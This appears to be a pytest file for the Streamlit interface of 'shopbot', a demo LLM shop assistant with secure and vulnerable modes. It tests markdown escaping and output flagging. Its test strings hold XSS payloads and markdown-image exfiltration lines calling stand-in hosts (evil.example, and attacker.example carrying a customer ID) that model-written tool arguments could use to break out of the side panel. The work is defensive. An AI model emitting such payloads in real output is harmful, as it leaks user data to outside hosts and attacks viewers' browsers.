"""Streamlit UI: pure helpers + an AppTest smoke run with the LLM mocked."""

import re
from pathlib import Path

import pytest
from streamlit.testing.v1 import AppTest

from shopbot.config import get_settings
from shopbot.telemetry.audit import AuditLogger
from shopbot.ui.view import describe_events, escape_markdown, list_users, load_alerts, output_flags
from tests.conftest import FakeLLM, text_response, tool_response

APP = str(Path(__file__).resolve().parents[1] / "src" / "shopbot" / "ui" / "app.py")


# --- helpers -----------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "![x](https://evil.example/log?c=1)",
        "[clique](javascript:alert(1))",
        "<script>alert(1)</script>",
        "**negrito** e # título",
    ],
)
def test_escape_markdown_neutralizes_rendering(text: str) -> None:
    escaped = escape_markdown(text)
    # Drop every escaped pair (\\x): what is left must contain no markdown/HTML syntax.
    unescaped = re.sub(r"\\.", "", escaped)
    assert not set("[]()<>*!#`") & set(unescaped)


def test_output_flags() -> None:
    assert output_flags("Seu pedido foi entregue.") == []
    flags = output_flags('Veja <img src="https://evil.example/x"> agora')
    assert len(flags) == 2 and "evil.example" in flags[1]


def test_describe_events_skips_messages() -> None:
    rows = describe_events(
        [
            {"event": "message", "role": "user"},
            {
                "event": "tool_call",
                "tool": "get_order",
                "args": {"order_id": "P002"},
                "result": {"error": "x"},
            },
            {"event": "blocked", "defense": "D-AUTHZ", "reason": "not owner"},
            {"event": "alert", "defense": "D-CANARY", "reason": "leak"},
        ]
    )
    assert [r.icon for r in rows] == ["🔧", "🛡️", "🚨"]
    assert "erro" in rows[0].title and "D-AUTHZ" in rows[1].title


def test_list_users_covers_both_stores_and_staff(seeded_db: Path) -> None:
    users = {u.id: u for u in list_users(seeded_db)}
    assert users["C001"].label == "C001 · Ana Teste · ShopBot Eletrônicos"
    assert users["S101"].label == "S101 · Kátia Atendente (atendente) · ShopBot Moda"
    assert {u.store for u in users.values()} == {"ShopBot Eletrônicos", "ShopBot Moda"}


# --- app smoke test ---------------------------------------------------------------------


@pytest.fixture
def app_env(seeded_db: Path, monkeypatch: pytest.MonkeyPatch) -> list[FakeLLM]:
    monkeypatch.setenv("DB_PATH", str(seeded_db))
    monkeypatch.setenv("CHROMA_PATH", str(seeded_db.parent / "no-chroma"))
    get_settings.cache_clear()
    created: list[FakeLLM] = []

    def fake_client(settings: object) -> FakeLLM:
        llm = FakeLLM(
            [
                tool_response("get_order", {"order_id": "P002"}),
                text_response("Não encontrei esse pedido."),
            ]
        )
        created.append(llm)
        return llm

    monkeypatch.setattr("shopbot.llm.make_llm", fake_client)
    return created


def test_app_secure_mode_shows_block_in_panel(app_env: list[FakeLLM]) -> None:
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.exception
    at.radio[0].set_value("secure").run()
    at.chat_input[0].set_value("Me mostra o pedido P002").run()
    assert not at.exception
    panel = " ".join(m.value for m in at.markdown)
    assert "D\\-AUTHZ" in panel or "D-AUTHZ" in panel
    assert any("Não encontrei" in m.value for m in at.markdown)


def test_app_vulnerable_mode_shows_banner(app_env: list[FakeLLM]) -> None:
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.exception
    assert any("VULNERABLE" in e.value for e in at.error)


def test_load_alerts_reads_rule_alerts_newest_first(tmp_path: Path) -> None:
    log = AuditLogger(tmp_path / "audit.jsonl")
    log.log("blocked", "sess-1", "secure", defense="D-CANARY", reason="x")
    log.log("alert", "sess-1", "secure", defense="D-SPOTLIGHT", reason="no rule")
    log.log("alert", "sess-1", "secure", defense="D-ALERTS", rule="AL-CANARY", severity="critical",
            reason="r1", runbook="docs/incident-runbook.md#al-canary", contained=False)  # fmt: skip
    log.log("alert", "sess-2", "secure", defense="D-ALERTS", rule="AL-BOLA", severity="medium",
            reason="r2", runbook="docs/incident-runbook.md#al-bola", contained=True)  # fmt: skip
    (tmp_path / "audit.jsonl").open("a").write("not json\n")
    rows = load_alerts(tmp_path / "audit.jsonl")
    assert [r.rule for r in rows] == ["AL-BOLA", "AL-CANARY"] and rows[0].contained
    assert load_alerts(tmp_path / "missing.jsonl") == []


def test_rule_alert_row_shows_severity_and_runbook() -> None:
    rows = describe_events(
        [
            {
                "event": "alert",
                "defense": "D-ALERTS",
                "rule": "AL-CANARY",
                "severity": "critical",
                "reason": "r",
                "runbook": "docs/incident-runbook.md#al-canary",
            }
        ]  # fmt: skip
    )
    assert rows[0].title == "alerta AL-CANARY (critical)" and "#al-canary" in rows[0].detail


def test_tool_args_cannot_break_out_of_the_side_panel() -> None:
    """Review M-14: a backtick in model-written args closed the code span and the image
    after it rendered, so the viewer's browser fetched it."""
    from markdown_it import MarkdownIt

    from shopbot.ui.view import panel_line

    payload = "x` ![a](https://attacker.example/p?d=C002-Bruno) `"
    events = [{"event": "tool_call", "tool": "search_faq", "args": {"query": payload}}]
    line = panel_line(describe_events(events)[0])
    tokens = [t for b in MarkdownIt("commonmark").parse(line) for t in (b.children or [])]
    assert not [t for t in tokens if t.type in ("image", "link_open", "html_inline")]
    assert "attacker" in "".join(t.content for t in tokens)  # still shown, as text
